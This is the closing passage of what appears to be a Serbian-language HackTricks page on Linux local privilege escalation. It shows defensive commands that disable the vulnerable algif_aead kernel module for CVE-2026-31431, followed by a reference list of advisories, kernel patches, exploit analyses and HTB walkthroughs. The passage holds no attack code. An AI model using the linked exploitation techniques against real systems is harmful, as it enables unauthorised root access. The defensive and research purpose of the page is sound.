Ako ranjivi interfejs pruža modul koji se može učitati:<sup>[[6]](#references)[[28]](#references)[[29]](#references)</sup>

```bash
echo "install algif_aead /bin/false" > /etc/modprobe.d/disable-algif.conf
rmmod algif_aead 2>/dev/null || true
```

Ako je preveden u kernel, neka obaveštenja su navodila blokiranje putanje inicijalizacije pomoću:<sup>[[28]](#references)</sup>

```bash
initcall_blacklist=algif_aead_init
```

Ovu vrstu mere ublažavanja vredi imati na umu i kod drugih LPE ranjivosti u kernelu: ako eksploatacija zavisi od određenog opcionalnog interfejsa, njegovo onemogućavanje ili stavljanje na crnu listu može prekinuti putanju eksploatacije i pre nego što bude dostupna potpuna nadogradnja kernela.<sup>[[6]](#references)[[28]](#references)</sup>



{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [HTB Bamboo – otmica skripte koja se izvršava kao root u PaperCut direktorijumu u koji korisnik može da upisuje](https://0xdf.gitlab.io/2026/02/03/htb-bamboo.html)
- [2] [HTB: Gavel](https://0xdf.gitlab.io/2026/03/14/htb-gavel.html)
- [3] [Tenable: Često postavljana pitanja o Copy Fail (CVE-2026-31431)](https://www.tenable.com/blog/copy-fail-cve-2026-31431-frequently-asked-questions-about-linux-kernel-privilege-escalation)
- [4] [Bezbednosno obaveštenje Openwall oss-security za CVE-2026-31431](https://www.openwall.com/lists/oss-security/2026/04/29/23)
- [5] [Ispravka za stabilnu verziju Linuxa: crypto: algif_aead – vraćanje na rad van mesta](https://git.kernel.org/stable/c/a664bf3d603dc3bdcf9ae47cc21e0daec706d7a5)
- [6] [Copy Fail — bezbednosno obaveštenje za CVE-2026-31431](https://copy.fail/)
- [7] [Tehnički izveštaj Theori / Xint](https://xint.io/blog/copy-fail-linux-distributions)
- [8] [Repozitorijum DirtyClone / README](https://github.com/rafaeldtinoco/security/tree/main/exploits/dirtyclone)
- [9] [JFrog: Analiza i iskorišćavanje Linux LPE varijante DirtyClone (CVE-2026-43503)](https://research.jfrog.com/post/dissecting-and-exploiting-linux-lpe-variant-dirtyclone-cve-2026-43503/)
- [10] [Ispravka za Linux: net: skb: očuvanje `SKBFL_SHARED_FRAG` u funkciji `__pskb_copy_fclone()` (`48f6a5356a33`)](https://git.kernel.org/pub/scm/linux/kernel/git/torvalds/linux.git/commit/?id=48f6a5356a33)
- [11] [Ranija mera ublažavanja za Linux: postavljanje vrednosti `SKBFL_SHARED_FRAG` za UDP pakete prosleđene bez kopiranja (`f4c50a4034e6`)](https://git.kernel.org/pub/scm/linux/kernel/git/torvalds/linux.git/commit/?id=f4c50a4034e6)
- [12] [ld.so(8) — stranica priručnika za Linux](https://man7.org/linux/man-pages/man8/ld.so.8.html)
- [13] [Git Hooks](https://git-scm.com/book/en/v2/Customizing-Git-Git-Hooks)
- [14] [crontab(5) — stranica priručnika za Linux](https://man7.org/linux/man-pages/man5/crontab.5.html)
- [15] [run-parts(8) — stranica priručnika za Debian](https://manpages.debian.org/bookworm/debianutils/run-parts.8.en.html)
- [16] [systemd.service](https://github.com/systemd/systemd/blob/main/man/systemd.service.xml)
- [17] [systemd.socket](https://github.com/systemd/systemd/blob/main/man/systemd.socket.xml)
- [18] [systemd.unit](https://github.com/systemd/systemd/blob/main/man/systemd.unit.xml)
- [19] [systemd.exec](https://github.com/systemd/systemd/blob/main/man/systemd.exec.xml)
- [20] [systemd.timer](https://github.com/systemd/systemd/blob/main/man/systemd.timer.xml)
- [21] [binfmt_misc — dokumentacija Linux kernela](https://www.kernel.org/doc/html/latest/admin-guide/binfmt-misc.html)
- [22] [Povezivanje MIME aplikacija](https://specifications.freedesktop.org/mime-apps/1.0.1/file.html)
- [23] [Specifikacija za Shared MIME-info](https://specifications.freedesktop.org/shared-mime-info/latest-single/)
- [24] [Specifikacija Desktop Entry](https://specifications.freedesktop.org/desktop-entry/latest-single/)
- [25] [pspy](https://github.com/DominicBreuker/pspy)
- [26] [Kconfig jezik](https://docs.kernel.org/kbuild/kconfig-language.html)
- [27] [Makefile за криптографију у Linux-у](https://raw.githubusercontent.com/torvalds/linux/master/crypto/Makefile)
- [28] [CERT VU#260001: ranjivost keša stranica Linux kernela AF_ALG](https://kb.cert.org/vuls/id/260001)
- [29] [modprobe(8) — stranica Linux priručnika](https://man7.org/linux/man-pages/man8/modprobe.8.html)
- [30] [0xdf — HTB: Нексус](https://0xdf.gitlab.io/2026/09/02/htb-nexus.html)
- [31] [Git `hash-object` documentation](https://git-scm.com/docs/git-hash-object)
- [32] [Git `ls-tree` documentation](https://git-scm.com/docs/git-ls-tree)
- [33] [Git configuration documentation](https://git-scm.com/docs/git-config)
- [34] [`openat2(2)` — stranica Linux priručnika](https://man7.org/linux/man-pages/man2/openat2.2.html)
- [35] [dokumentacija za systemd generatore](https://github.com/systemd/systemd/blob/main/man/systemd.generator.xml)
- [36] [Elastic Security Labs — inženjering detekcije za Linux: mehanizmi perzistencije](https://www.elastic.co/security-labs/threat-command/primer-on-persistence-mechanisms)
- [37] [0xdf — HTB: MakeSense](https://0xdf.gitlab.io/2026/10/31/htb-makesense.html)
